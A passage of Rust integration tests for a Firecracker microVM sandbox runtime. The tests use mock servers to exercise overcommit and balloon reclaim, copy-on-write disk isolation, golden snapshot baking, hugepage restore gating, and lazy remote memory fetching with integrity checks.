    assert_eq!(written, u64::try_from(binary_payload.len()).expect("u64"));

    // 4. Native stat_path.
    let stat = client
        .stat_path(4, file_path.display().to_string())
        .expect("stat_path should succeed");
    assert!(stat.exists && stat.is_file && !stat.is_dir);
    assert_eq!(
        stat.size_bytes,
        u64::try_from(binary_payload.len()).expect("u64")
    );

    // 5. Native read_file full binary round-trip.
    let read_full = client
        .read_file(5, file_path.display().to_string(), None)
        .expect("read_file full should succeed");
    assert!(!read_full.truncated);
    assert_eq!(read_full.data, binary_payload);

    // 6. Native read_file bounded truncation check.
    let read_head = client
        .read_file(6, file_path.display().to_string(), Some(4))
        .expect("read_file truncated should succeed");
    assert!(read_head.truncated);
    assert_eq!(read_head.data, b"\x00\x01\xffh");

    // 7. Native list_dir.
    let entries = client
        .list_dir(7, nested_dir.display().to_string())
        .expect("list_dir should succeed");
    assert_eq!(entries.len(), 1);
    assert_eq!(entries[0].name, "payload.bin");
    assert!(entries[0].is_file);
    assert_eq!(
        entries[0].size_bytes,
        u64::try_from(binary_payload.len()).expect("u64")
    );

    server
        .join()
        .expect("mock guest server should exit cleanly");
    fs::remove_dir_all(&root).expect("cleanup temp dir");
}

/// Oracle 8: Overcommit (CPU/memory oversubscription) capacity ceilings,
/// progressive `virtio-balloon` `PATCH /balloon` reclaim at soft watermark (75%),
/// and fail-closed `HostMemoryPressure` OOM guard at hard watermark (85%).
#[allow(clippy::too_many_lines)]
#[test]
fn overcommit_admission_balloon_reclaim_and_oom_guard_oracle() {
    use mabox_node::{BalloonConfig, HostMemoryInfo, OvercommitConfig};

    let root = unique_temp_dir("wave5-overcommit-oracle");
    let fake_fc = write_fake_firecracker(&root);
    let rootfs = root.join("base.ext4");
    let kernel = root.join("vmlinux");
    fs::write(&rootfs, b"overcommit-rootfs").expect("write rootfs");
    fs::write(&kernel, b"overcommit-kernel").expect("write kernel");

    let mut config = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, root.join("state"));
    config.overcommit = OvercommitConfig {
        cpu_ratio: 4.0,
        memory_ratio: 2.0,
        host_memory_reserve_mib: 512,
        max_host_memory_utilization_pct: 85,
        max_host_cpu_utilization_pct: 0,
        balloon_reclaim_threshold_pct: 75,
        max_allocated_cpu: 4,
        max_allocated_memory_mib: 1024,
        ..OvercommitConfig::default()
    };
    config.balloon = Some(BalloonConfig {
        amount_mib: 64,
        deflate_on_oom: true,
        stats_polling_interval_s: 0,
        free_page_reporting: Some(true),
    });

    let healthy_host = HostMemoryInfo {
        total_mib: 16_384,
        available_mib: 10_000,
        zram: None,
    };
    assert_eq!(
        config
            .overcommit
            .effective_advertised_capacity(4, Some(&healthy_host)),
        (16, (16_384 - 512) * 2)
    );
    let pressured_host = HostMemoryInfo {
        total_mib: 16_384,
        available_mib: 2_000,
        zram: None,
    };
    assert_eq!(
        config
            .overcommit
            .effective_advertised_capacity(4, Some(&pressured_host)),
        (0, 0)
    );

    let mut runtime = FirecrackerRuntime::new(config);
    let spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 2,
        memory_mib: 512,
        hard_ttl: None,
        lease_ttl: None,
        renewal_window: Duration::from_secs(30),
    };

    let id = SandboxId::new("overcommit-vm-1").expect("valid id");
    let sandbox_dir = root.join("state/sandboxes/overcommit-vm-1");
    let sock_path = sandbox_dir.join("firecracker.sock");
    let pid_path = sandbox_dir.join("firecracker.pid");
    let (fc_srv, fc_rx) = spawn_mock_fc_server(sock_path, pid_path, "PATCH /balloon ");

    runtime
        .launch_with_policy(&id, &spec, &SandboxPolicy::default())
        .expect("initial launch within overcommit ceiling should succeed");
    assert_eq!(runtime.allocated_capacity(), (2, 512));

    let too_many_cpus = SandboxSpec {
        vcpu_count: 4,
        memory_mib: 256,
        ..spec.clone()
    };
    let cpu_err = runtime
        .check_overcommit_admission(Some(&too_many_cpus), Some(&healthy_host))
        .expect_err("exceeding max_allocated_cpu must fail closed");
    assert!(matches!(
        cpu_err,
        FirecrackerRuntimeError::CapacityExceeded {
            resource: "cpu",
            ..
        }
    ));

    let soft_pressure = HostMemoryInfo {
        total_mib: 16_384,
        available_mib: 3_600,
        zram: None,
    };
    runtime
        .check_overcommit_admission(Some(&spec), Some(&soft_pressure))
        .expect("soft pressure below hard watermark should trigger balloon reclaim and admit");
    fc_srv
        .join()
        .expect("mock fc server should receive PATCH /balloon");
    let captured = fc_rx.recv().expect("captured fc requests");
    let balloon_patch = captured
        .iter()
        .find(|(line, _)| line.starts_with("PATCH /balloon "))
        .expect("expected live PATCH /balloon inflation request under soft pressure");
    let new_target = balloon_patch.1["amount_mib"]
        .as_u64()
        .expect("numeric balloon amount_mib");
    assert!(
        new_target > 64 && new_target <= 256,
        "balloon should inflate progressively from 64 MiB toward <= 50% guest RAM, got {new_target}"
    );

    let oom_err = runtime
        .check_overcommit_admission(Some(&spec), Some(&pressured_host))
        .expect_err("hard physical RAM watermark must fail closed to protect host from OOM");
    assert!(matches!(
        oom_err,
        FirecrackerRuntimeError::HostMemoryPressure {
            used_pct: 87,
            max_pct: 85,
            ..
        }
    ));

    runtime.destroy(&id).expect("destroy overcommit sandbox");
    assert_eq!(runtime.allocated_capacity(), (0, 0));
    fs::remove_dir_all(&root).expect("cleanup temp dir");
}

#[allow(clippy::too_many_lines)]
#[test]
fn ficlone_cow_disk_isolation_and_golden_bake_oracle() {
    use mabox_node::GoldenBakeRequest;
    use mabox_protocol::{Frame, Payload, read_frame, write_frame};
    use mabox_storage::{
        CompressedObjectStore, Digest, FilesystemObjectStore, LayerStoreConfig,
        ObjectArtifactBackend,
    };
    use std::sync::Arc;

    let root = unique_temp_dir("wave6-ficlone-golden");
    let remote_dir = root.join("remote-cas");
    let backend = Arc::new(
        ObjectArtifactBackend::new(CompressedObjectStore::with_defaults(
            FilesystemObjectStore::new(&remote_dir),
        ))
        .with_positive_existence_cache(),
    );

    // Part A: Strict FICLONE / CoW writable disk isolation + zero-fsync clone stats.
    let store = LayerStore::with_backend(
        root.join("store"),
        LayerStoreConfig::default(),
        backend.clone(),
    )
    .with_chunked_lazy_memory(true);
    let mut base_bytes = vec![0_u8; 256 * 1024];
    for (idx, chunk) in base_bytes.chunks_mut(PAGE).enumerate() {
        chunk.copy_from_slice(&make_page(0xC000, idx));
    }
    let base_file = root.join("base-disk.ext4");
    fs::write(&base_file, &base_bytes).expect("write base disk");
    let base_blob = store.put_file(&base_file).expect("import base disk");
    let expected_base_digest = Digest::from_bytes(&base_bytes);
    assert_eq!(base_blob.digest, expected_base_digest);

    let writable = store
        .create_writable_layer("cow-child-a", &base_blob.digest)
        .expect("create writable layer via CoW clone");
    let stats_after_create = store.disk_clone_stats();
    assert_eq!(
        stats_after_create.reflink_hits + stats_after_create.copy_fallbacks,
        1,
        "exactly one CoW clone must be recorded"
    );
    assert_eq!(
        stats_after_create.reflink_bytes + stats_after_create.copy_bytes,
        256 * 1024
    );

    // Heavily mutate the cloned writable file (including overwriting page 0 and page 31).
    {
        let mut f = OpenOptions::new()
            .read(true)
            .write(true)
            .open(&writable.path)
            .expect("open cloned writable disk");
        f.seek(SeekFrom::Start(0)).expect("seek 0");
        f.write_all(&vec![0xAA_u8; PAGE]).expect("mutate page 0");
        f.seek(SeekFrom::Start(u64::try_from(31 * PAGE).expect("fits u64")))
            .expect("seek 31");
        f.write_all(&vec![0x55_u8; PAGE]).expect("mutate page 31");
    }

    // Immutable CAS base blob MUST remain 100% bit-identical after mutating CoW clone!
    let base_cas_path = store.resolve(&base_blob.digest).expect("resolve base CAS");
    let base_after = fs::read(&base_cas_path).expect("read base CAS");
    assert_eq!(
        Digest::from_bytes(&base_after),
        expected_base_digest,
        "FICLONE CoW clone mutation MUST NEVER corrupt immutable base CAS blob"
    );
    assert_eq!(base_after, base_bytes);

    // Commit checkpoint with writable_delta + restore to second child via CoW clone.
    let vmstate = root.join("vmstate.bin");
    fs::write(&vmstate, b"golden-vmstate").expect("write vmstate");
    let mem = root.join("mem.bin");
    fs::write(&mem, vec![0_u8; 512 * 1024]).expect("write mem");
    let manifest = store
        .commit_checkpoint(
            "cow-child-a",
            "cp-cow-1",
            &base_blob.digest,
            &writable.path,
            &vmstate,
            &mem,
        )
        .expect("commit checkpoint");
    assert!(manifest.writable_delta.is_some());
    assert!(manifest.memory_chunk_index.is_some());

    let prepared = store
        .prepare_checkpoint_for_lazy_uffd("cow-child-b", "cow-child-a", "cp-cow-1")
        .expect("prepare checkpoint via CoW clone");
    let restored_disk = fs::read(&prepared.writable_rootfs).expect("read child-b disk");
    assert_eq!(&restored_disk[0..PAGE], &vec![0xAA_u8; PAGE][..]);
    assert_eq!(
        &restored_disk[31 * PAGE..32 * PAGE],
        &vec![0x55_u8; PAGE][..]
    );
    assert_eq!(&restored_disk[PAGE..2 * PAGE], &base_bytes[PAGE..2 * PAGE]);
    let stats_after_restore = store.disk_clone_stats();
    assert_eq!(
        stats_after_restore.reflink_hits + stats_after_restore.copy_fallbacks,
        2
    );

    // Part B: Automated Golden Snapshot baking + default profile auto-clone.
    let fake_fc = write_fake_firecracker(&root);
    let state_dir = root.join("node-state");
    let mut cfg = FirecrackerRuntimeConfig::new(&fake_fc, "/vmlinux", &state_dir);
    cfg.chunked_lazy_memory = true;
    cfg.incremental_snapshots = true;
    let mut runtime = FirecrackerRuntime::new_with_backend(cfg, backend);

    let bake_sandbox_dir = state_dir.join("sandboxes").join("golden-default");
    let bake_sock = bake_sandbox_dir.join("firecracker.sock");
    let bake_pid = bake_sandbox_dir.join("firecracker.pid");
    let bake_pid_for_vsock = bake_pid.clone();
    let guest_vsock_path = bake_sandbox_dir.join("guest.vsock");

    // Mock Firecracker server handling boot -> pause -> snapshot/create (writing real files!).
    let fc_bake_srv = thread::spawn(move || {
        let deadline = Instant::now() + Duration::from_secs(5);
        while !bake_pid.is_file() {
            assert!(Instant::now() < deadline, "timed out waiting for bake pid");
            thread::sleep(Duration::from_millis(5));
        }
        let listener = UnixListener::bind(&bake_sock).expect("bind bake fc socket");
        let (stream, _) = listener.accept().expect("accept bake fc");
        let mut reader = BufReader::new(stream);
        while let Some((req_line, body)) = read_http_request(&mut reader) {
            if req_line.starts_with("PUT /snapshot/create ") {
                let payload: serde_json::Value =
                    serde_json::from_slice(&body).expect("snapshot json");
                let snap = payload["snapshot_path"].as_str().expect("snapshot_path");
                let mem_path = payload["mem_file_path"].as_str().expect("mem_file_path");
                fs::write(snap, b"baked-golden-vmstate").expect("write snap");
                let mut baked_mem = vec![0_u8; 512 * 1024];
                baked_mem[0..PAGE].copy_from_slice(&make_page(0x601D, 0));
                fs::write(mem_path, &baked_mem).expect("write baked mem");
            }
            reader
                .get_mut()
                .write_all(b"HTTP/1.1 204 No Content\r\n\r\n")
                .expect("write 204");
            if req_line.starts_with("PUT /snapshot/create ") {
                break;
            }
        }
    });

    // Mock guest-agent over Firecracker vsock handling readiness probe (/bin/true) + warmup cmd.
    let vsock_srv = thread::spawn(move || {
        let deadline = Instant::now() + Duration::from_secs(5);
        while !bake_pid_for_vsock.is_file() {
            assert!(Instant::now() < deadline, "timed out waiting for bake pid");
            thread::sleep(Duration::from_millis(5));
        }
        let listener = UnixListener::bind(&guest_vsock_path).expect("bind bake vsock");
        for _ in 0..2 {
            let (mut stream, _) = listener.accept().expect("accept vsock");
            let mut reader = BufReader::new(stream.try_clone().expect("clone vsock"));
            let mut connect_line = String::new();
            reader
                .read_line(&mut connect_line)
                .expect("read CONNECT line");
            assert!(connect_line.starts_with("CONNECT 1024"));
            stream.write_all(b"OK 1024\n").expect("write vsock OK");
            let frame = read_frame(&mut reader).expect("read guest exec frame");
            let req_id = frame.request_id;
            assert!(matches!(frame.payload, Payload::Exec { .. }));
            write_frame(
                &mut stream,
                &Frame::new(
                    req_id,
                    Payload::ExecFinished {
                        exit_code: 0,
                        oom_killed: false,
                    },
                ),
            )
            .expect("write ExecFinished");
        }
    });

    let spec = SandboxSpec {
        image_ref: base_file.display().to_string(),
        vcpu_count: 1,
        memory_mib: 256,
        hard_ttl: Some(Duration::from_secs(3600)),
        lease_ttl: Some(Duration::from_secs(600)),
        renewal_window: Duration::from_secs(30),
    };
    let baked = runtime
        .bake_golden_snapshot(&GoldenBakeRequest {
            profile_name: "default".to_owned(),
            sandbox_id: "golden-default".to_owned(),
            checkpoint_id: "v1".to_owned(),
            spec: spec.clone(),
            policy: SandboxPolicy::default(),
            warmup_command: Some((
                "/bin/sh".to_owned(),
                vec!["-c".to_owned(), "echo warm".to_owned()],
            )),
            ready_timeout: Duration::from_secs(5),
            huge_pages: None,
        })
        .expect("bake_golden_snapshot should succeed");
    fc_bake_srv.join().expect("fc bake mock joined");
    vsock_srv.join().expect("vsock mock joined");

    assert_eq!(baked.profile_name, "default");
    assert_eq!(baked.golden_snapshot.source_sandbox, "golden-default");
    assert_eq!(baked.golden_snapshot.checkpoint_id, "v1");
    assert!(
        baked.manifest.memory_chunk_index.is_some(),
        "baked golden snapshot must carry MemoryChunkIndex for cross-node lazy UFFD"
    );
    assert!(
        !state_dir.join("sandboxes").join("golden-default").exists(),
        "baking VM sandbox dir must be completely cleaned up"
    );

    // Now install baked profile into a fresh runtime and launch a default sandbox
    // WITHOUT setting policy.profile: it must automatically clone the golden snapshot!
    let mut cfg2 = FirecrackerRuntimeConfig::new(&fake_fc, "/vmlinux", &state_dir);
    let mut catalog = ProfileCatalog::builtin();
    catalog
        .upsert(baked.profile.clone())
        .expect("upsert baked default profile");
    cfg2.profiles = catalog;
    let mut runtime2 = FirecrackerRuntime::new(cfg2);
    let cloned_id = SandboxId::new("auto-golden-sb").expect("valid id");
    let clone_dir = state_dir.join("sandboxes").join("auto-golden-sb");
    let (clone_srv, clone_rx) = spawn_mock_fc_server(
        clone_dir.join("firecracker.sock"),
        clone_dir.join("firecracker.pid"),
        "PATCH /vm ",
    );
    runtime2
        .launch_with_policy(&cloned_id, &spec, &SandboxPolicy::default())
        .expect("default sandbox launch should transparently clone baked golden snapshot");
    clone_srv.join().expect("clone fc mock joined");
    let clone_reqs = clone_rx.recv().expect("captured clone requests");
    assert!(
        clone_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /snapshot/load ")),
        "default launch with baked default profile must use PUT /snapshot/load, got: {clone_reqs:?}"
    );
    assert!(
        !clone_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /boot-source ")),
        "golden-cloned launch must skip kernel boot-source"
    );
    // Verify per-sandbox relative rootfs.ext4 symlink points to the cloned VM's
    // own isolated CoW writable rootfs (not the destroyed golden baking VM!).
    let clone_rootfs_link = clone_dir.join("rootfs.ext4");
    let clone_rootfs_target = fs::read_link(&clone_rootfs_link).expect("clone rootfs.ext4 symlink");
    assert!(
        clone_rootfs_target
            .to_string_lossy()
            .contains("auto-golden-sb"),
        "cloned VM rootfs.ext4 must point to its own isolated writable layer, got {}",
        clone_rootfs_target.display()
    );
    runtime2.destroy(&cloned_id).expect("destroy cloned vm");
    fs::remove_dir_all(&root).expect("cleanup temp dir");
}

#[allow(clippy::too_many_lines)]
#[test]
fn bake_golden_2m_hugetlbfs_stamps_compat_and_gates_4k_vs_2m_restore() {
    use mabox_control::{ProfileCatalog, ProfileHugePages};
    use mabox_node::GoldenBakeRequest;
    use mabox_protocol::{Frame, Payload, read_frame, write_frame};
    use std::io::{BufRead, BufReader, Write};
    use std::os::unix::net::UnixListener;
    use std::sync::mpsc;
    use std::thread;

    let root = unique_temp_dir("bake-golden-2m");
    let state_dir = root.join("state");
    let fake_fc = write_fake_firecracker(&root);
    let rootfs = root.join("rootfs.ext4");
    fs::write(&rootfs, vec![0x42_u8; 64 * 1024]).expect("write rootfs");

    let mut cfg = FirecrackerRuntimeConfig::new(&fake_fc, "/vmlinux", &state_dir);
    cfg.chunked_lazy_memory = true;
    cfg.incremental_snapshots = true;
    cfg.uffd_lazy_memory = true;
    let mut runtime = FirecrackerRuntime::new(cfg);

    let bake_dir = state_dir.join("sandboxes").join("golden-ci-2m");
    let bake_sock = bake_dir.join("firecracker.sock");
    let bake_pid = bake_dir.join("firecracker.pid");
    let bake_pid_for_vsock = bake_pid.clone();
    let guest_vsock_path = bake_dir.join("guest.vsock");

    let (fc_bake_tx, fc_bake_rx) = mpsc::channel();
    let fc_bake_srv = thread::spawn(move || {
        let deadline = Instant::now() + Duration::from_secs(5);
        while !bake_pid.is_file() {
            assert!(Instant::now() < deadline, "timed out waiting for bake pid");
            thread::sleep(Duration::from_millis(5));
        }
        let listener = UnixListener::bind(&bake_sock).expect("bind bake fc socket");
        let (stream, _) = listener.accept().expect("accept bake fc");
        let mut reader = BufReader::new(stream);
        let mut captured: Vec<(String, String)> = Vec::new();
        while let Some((req_line, body)) = read_http_request(&mut reader) {
            if req_line.starts_with("PUT /snapshot/create ") {
                let payload: serde_json::Value =
                    serde_json::from_slice(&body).expect("snapshot json");
                let snap = payload["snapshot_path"].as_str().expect("snapshot_path");
                let mem_path = payload["mem_file_path"].as_str().expect("mem_file_path");
                fs::write(snap, b"baked-golden-2m-vmstate").expect("write snap");
                fs::write(mem_path, vec![0_u8; 2 * 1024 * 1024]).expect("write baked 2m mem");
            }
            captured.push((
                req_line.clone(),
                String::from_utf8_lossy(&body).into_owned(),
            ));
            reader
                .get_mut()
                .write_all(b"HTTP/1.1 204 No Content\r\n\r\n")
                .expect("write 204");
            if req_line.starts_with("PUT /snapshot/create ") {
                break;
            }
        }
        let _ = fc_bake_tx.send(captured);
    });

    let vsock_srv = thread::spawn(move || {
        let deadline = Instant::now() + Duration::from_secs(5);
        while !bake_pid_for_vsock.is_file() {
            assert!(Instant::now() < deadline, "timed out waiting for bake pid");
            thread::sleep(Duration::from_millis(5));
        }
        let listener = UnixListener::bind(&guest_vsock_path).expect("bind bake vsock");
        let (mut stream, _) = listener.accept().expect("accept vsock");
        let mut reader = BufReader::new(stream.try_clone().expect("clone vsock"));
        let mut connect_line = String::new();
        reader
            .read_line(&mut connect_line)
            .expect("read CONNECT line");
        assert!(connect_line.starts_with("CONNECT 1024"));
        stream.write_all(b"OK 1024\n").expect("write vsock OK");
        let frame = read_frame(&mut reader).expect("read guest exec frame");
        let req_id = frame.request_id;
        assert!(matches!(frame.payload, Payload::Exec { .. }));
        write_frame(
            &mut stream,
            &Frame::new(
                req_id,
                Payload::ExecFinished {
                    exit_code: 0,
                    oom_killed: false,
                },
            ),
        )
        .expect("write ExecFinished");
    });

    let spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 4,
        memory_mib: 8192,
        hard_ttl: Some(Duration::from_secs(3600)),
        lease_ttl: Some(Duration::from_secs(600)),
        renewal_window: Duration::from_secs(30),
    };
    let baked = runtime
        .bake_golden_snapshot(&GoldenBakeRequest {
            profile_name: "ci-runner".to_owned(),
            sandbox_id: "golden-ci-2m".to_owned(),
            checkpoint_id: "v1-2m".to_owned(),
            spec: spec.clone(),
            policy: SandboxPolicy::default(),
            warmup_command: None,
            ready_timeout: Duration::from_secs(5),
            huge_pages: Some(mabox_node::HugePagesConfig::Hugetlbfs2M),
        })
        .expect("2 MiB golden bake should succeed");
    fc_bake_srv.join().expect("fc bake mock joined");
    vsock_srv.join().expect("vsock mock joined");
    let bake_reqs = fc_bake_rx.recv().expect("captured bake requests");

    let mc_body = bake_reqs
        .iter()
        .find(|(line, _)| line.starts_with("PUT /machine-config "))
        .map(|(_, body)| body.as_str())
        .expect("PUT /machine-config must be sent");
    let mc_json: serde_json::Value = serde_json::from_str(mc_body).expect("machine-config JSON");
    assert_eq!(mc_json["huge_pages"], "2M");
    assert_eq!(mc_json["track_dirty_pages"], false);
    assert!(
        !bake_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /balloon ")),
        "2 MiB hugetlbfs bake must not configure virtio-balloon"
    );

    assert_eq!(
        baked
            .manifest
            .runtime_compat
            .as_ref()
            .and_then(|c| c.huge_pages.as_deref()),
        Some("2m"),
        "manifest runtime_compat must record huge_pages=2m"
    );
    assert_eq!(baked.profile.huge_pages, Some(ProfileHugePages::Size2M));
    assert!(!baked.profile.track_dirty_pages);
    assert_eq!(baked.profile.balloon_mib, None);
    assert!(baked.profile.prefer_uffd);

    // An explicit 4 KiB profile pointing at the 2 MiB golden snapshot MUST NOT restore
    // it (Firecracker forbids 2M -> 4K format flipping) and must fall back to cold boot.
    let mut mismatched_profile = baked.profile.clone();
    mismatched_profile.name = "explicit-4k".to_owned();
    mismatched_profile.huge_pages = Some(ProfileHugePages::None);

    let mut cfg2 = FirecrackerRuntimeConfig::new(&fake_fc, "/vmlinux", &state_dir);
    let mut catalog = ProfileCatalog::builtin();
    catalog
        .upsert(mismatched_profile)
        .expect("upsert explicit-4k profile");
    cfg2.profiles = catalog;
    let mut runtime2 = FirecrackerRuntime::new(cfg2);
    let sb_id = SandboxId::new("fallback-4k-sb").expect("valid id");
    let sb_dir = state_dir.join("sandboxes").join("fallback-4k-sb");
    let (sb_srv, sb_rx) = spawn_mock_fc_server(
        sb_dir.join("firecracker.sock"),
        sb_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let policy_4k = SandboxPolicy {
        profile: Some("explicit-4k".to_owned()),
        ..SandboxPolicy::default()
    };
    runtime2
        .launch_with_policy(&sb_id, &spec, &policy_4k)
        .expect("mismatched 4K profile should cleanly fall back to cold boot");
    sb_srv.join().expect("cold-boot mock joined");
    let sb_reqs = sb_rx.recv().expect("captured cold-boot requests");
    assert!(
        sb_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /boot-source ")),
        "4K profile against 2M golden snapshot must fall back to cold boot, got: {sb_reqs:?}"
    );
    assert!(
        !sb_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /snapshot/load ")),
        "4K profile must never load a 2M golden snapshot"
    );
    runtime2.destroy(&sb_id).expect("destroy fallback vm");
    fs::remove_dir_all(&root).expect("cleanup temp dir");
}

#[allow(clippy::too_many_lines)]
#[test]
fn remote_chunked_range_get_uffd_lazy_and_corrupt_fail_closed_oracle() {
    use mabox_storage::{
        CompressedObjectStore, FilesystemObjectStore, LayerStoreConfig, ObjectArtifactBackend,
    };
    use std::sync::Arc;

    let root = unique_temp_dir("wave6-lazy-range-uffd");
    let remote_dir = root.join("remote-gcs-sim");
    let backend = Arc::new(
        ObjectArtifactBackend::new(CompressedObjectStore::with_defaults(
            FilesystemObjectStore::new(&remote_dir),
        ))
        .with_positive_existence_cache(),
    );

    // Node A commits a 2 MiB (8 x 256 KiB chunks) VM checkpoint with chunked lazy memory enabled.
    let node_a = LayerStore::with_backend(
        root.join("node-a"),
        LayerStoreConfig::default(),
        backend.clone(),
    )
    .with_chunked_lazy_memory(true)
    .with_remote_prefetch_chunks(1);

    let total_pages = 512_usize; // 2 MiB
    let total_bytes = total_pages * PAGE;
    let mut oracle_ram = vec![0_u8; total_bytes];
    // Chunks 0, 2, 5, 7 have PRNG data; chunks 1, 3, 4, 6 are all-zero (0 network bytes!).
    for chunk_idx in [0_usize, 2, 5, 7] {
        let start_page = chunk_idx * 64; // 64 * 4 KiB = 256 KiB
        for p in start_page..start_page + 64 {
            oracle_ram[p * PAGE..(p + 1) * PAGE].copy_from_slice(&make_page(0x7700, p));
        }
    }
    let rootfs_file = root.join("base.ext4");
    fs::write(&rootfs_file, b"lazy-uffd-rootfs").expect("write rootfs");
    let base_blob = node_a.put_file(&rootfs_file).expect("put base");
    let writable = node_a
        .create_writable_layer("sb-cold", &base_blob.digest)
        .expect("writable");
    let vmstate_file = root.join("vmstate.bin");
    fs::write(&vmstate_file, b"lazy-uffd-vmstate").expect("vmstate");
    let mem_file = root.join("mem.bin");
    fs::write(&mem_file, &oracle_ram).expect("write 2 MiB mem");

    let manifest = node_a
        .commit_checkpoint(
            "sb-cold",
            "cp-lazy-1",
            &base_blob.digest,
            &writable.path,
            &vmstate_file,
            &mem_file,
        )
        .expect("commit chunked lazy checkpoint");
    let chunk_index = manifest
        .memory_chunk_index
        .as_ref()
        .expect("manifest must carry memory_chunk_index");
    assert_eq!(chunk_index.chunks.len(), 8);
    for zero_chunk in [1_usize, 3, 4, 6] {
        assert_eq!(
            chunk_index.chunks[zero_chunk].blob_len, 0,
            "zero chunk {zero_chunk} must occupy 0 bytes in chunked_blob"
        );
    }

    // Node B has a completely EMPTY local CAS (cold node!).
    let node_b = LayerStore::with_backend(
        root.join("node-b"),
        LayerStoreConfig::default(),
        backend.clone(),
    )
    .with_remote_prefetch_chunks(1);
    let prepared = node_b
        .prepare_checkpoint_for_lazy_uffd("sb-cold-b", "sb-cold", "cp-lazy-1")
        .expect("cold node lazy prepare should succeed without downloading full memory");
    let view = node_b
        .open_memory_snapshot_view(&prepared.manifest)
        .expect("cold node lazy view should open immediately");
    assert!(
        view.is_lazy_remote(),
        "cold node must open MemorySnapshotView in LazyRemote Range-GET mode"
    );

    let regions = UffdRegionMap::new(vec![GuestRegionUffdMapping {
        base_host_virt_addr: REGION_A_BASE,
        size: total_bytes,
        offset: 0,
        page_size: Some(PAGE),
    }])
    .expect("valid region map");
    let bitmaps = vec![RegionBitmap::new(total_pages)];
    let removed = vec![RegionBitmap::new(total_pages)];
    let mut guest_ram = SimulatedGuestRam::new(regions.clone(), total_bytes);
    let stats = UffdStats::default();
    let source = ViewPageSource { view: view.clone() };

    // 1) Fault inside all-zero chunk 3 (page 192): must resolve via UFFDIO_ZEROPAGE with 0 remote fetches!
    let zero_fault_va = REGION_A_BASE + u64::try_from(192 * PAGE).expect("fits u64");
    resolve_fault_with_removed_ops(
        &regions,
        &bitmaps,
        &removed,
        &source,
        &mut guest_ram,
        &stats,
        zero_fault_va,
        4,
    )
    .expect("zero chunk fault should succeed");
    let stats_after_zero = view.lazy_stats();
    assert_eq!(stats_after_zero.remote_range_fetches, 0);
    assert!(stats_after_zero.zero_chunk_hits >= 1);
    assert_eq!(guest_ram.zero_calls, 1);

    // 2) Fault inside non-zero chunk 2 (page 128): must fetch ONLY chunk 2 (and never download chunks 0, 5, 7!).
    let chunk2_page0_va = REGION_A_BASE + u64::try_from(128 * PAGE).expect("fits u64");
    resolve_fault_with_removed_ops(
        &regions,
        &bitmaps,
        &removed,
        &source,
        &mut guest_ram,
        &stats,
        chunk2_page0_va,
        4,
    )
    .expect("chunk 2 fault should succeed");
    let stats_after_first = view.lazy_stats();
    assert_eq!(stats_after_first.remote_range_fetches, 1);
    assert!(
        stats_after_first.remote_bytes_fetched < chunk_index.chunked_blob.bytes / 2,
        "lazy range-GET must fetch only touched chunk(s), not full blob: fetched={} total={}",
        stats_after_first.remote_bytes_fetched,
        chunk_index.chunked_blob.bytes
    );
    assert_eq!(
        &guest_ram.ram[128 * PAGE..132 * PAGE],
        &oracle_ram[128 * PAGE..132 * PAGE]
    );

    // 3) Second fault inside the SAME chunk 2 (page 160): must hit local write-through cache (0 new remote fetches!).
    let chunk2_page32_va = REGION_A_BASE + u64::try_from(160 * PAGE).expect("fits u64");
    resolve_fault_with_removed_ops(
        &regions,
        &bitmaps,
        &removed,
        &source,
        &mut guest_ram,
        &stats,
        chunk2_page32_va,
        4,
    )
    .expect("chunk 2 cached fault should succeed");
    let stats_after_cached = view.lazy_stats();
    assert_eq!(
        stats_after_cached.remote_range_fetches, 1,
        "repeated fault in same chunk must hit local write-through cache without remote fetch"
    );
    assert!(stats_after_cached.cache_hits >= 1);
    assert_eq!(
        &guest_ram.ram[160 * PAGE..164 * PAGE],
        &oracle_ram[160 * PAGE..164 * PAGE]
    );

    // 4) Chaos Fail-Closed Integrity Oracle: flip 1 byte inside chunk 5 of remote chunked_blob!
    let chunked_digest = &chunk_index.chunked_blob.digest;
    let remote_blob_path = remote_dir
        .join("blobs/sha256")
        .join(&chunked_digest.as_str()[..2])
        .join(&chunked_digest.as_str()[2..]);
    let mut remote_bytes = fs::read(&remote_blob_path).expect("read remote chunked_blob");
    let c5 = &chunk_index.chunks[5];
    let corrupt_pos = usize::try_from(c5.blob_offset).expect("fits usize")
        + usize::try_from(c5.blob_len / 2).expect("fits usize");
    remote_bytes[corrupt_pos] ^= 0xFF;
    fs::write(&remote_blob_path, &remote_bytes).expect("write corrupted remote chunked_blob");

    let node_c =
        LayerStore::with_backend(root.join("node-c"), LayerStoreConfig::default(), backend)
            .with_remote_prefetch_chunks(0);
    let prepared_c = node_c
        .prepare_checkpoint_for_lazy_uffd("sb-cold-c", "sb-cold", "cp-lazy-1")
        .expect("prepare on node C");
    let view_c = node_c
        .open_memory_snapshot_view(&prepared_c.manifest)
        .expect("open lazy view on node C");
    let mut buf = vec![0_u8; PAGE];
    let chunk5_offset = u64::try_from(5 * 64 * PAGE).expect("fits u64");
    let corrupt_err = view_c
        .read_at(chunk5_offset, &mut buf)
        .expect_err("corrupted remote chunk MUST fail closed");
    assert!(
        matches!(
            corrupt_err,
            StorageError::CorruptBlob { .. } | StorageError::Backend(_)
        ),
        "expected fail-closed CorruptBlob or decompression error, got {corrupt_err:?}"
    );
    fs::remove_dir_all(&root).expect("cleanup temp dir");
}

#[allow(clippy::too_many_lines)]
#[test]
fn bin_packing_defrag_fencing_metering_and_autoscaler_oracle() {
    use mabox_control::autoscaler::{
        AutoscalerPolicy, AutoscalerState, CloudWorkerInstance, GceWorkerConfig, GceWorkerDriver,
    };
    use mabox_control::{
        ControlError, ControlPlane, CreateRequest, DefragConfig, IdempotencyKey, MemoryStore,
        NodeEvent, NodeId, SandboxKey, SandboxStateWire, SchedulerStrategy,
    };
    use std::collections::BTreeMap;

    let mut plane = ControlPlane::new(MemoryStore::default());
    for node_name in ["node-a", "node-b", "node-c"] {
        plane
            .heartbeat(NodeId::new(node_name).expect("node"), 4, 8192, 10_000)
            .expect("heartbeat");
    }

    let make_create =
        |tenant: &str, sb: &str, vcpu: u8, mem: u32, key: &str, now: u64| CreateRequest {
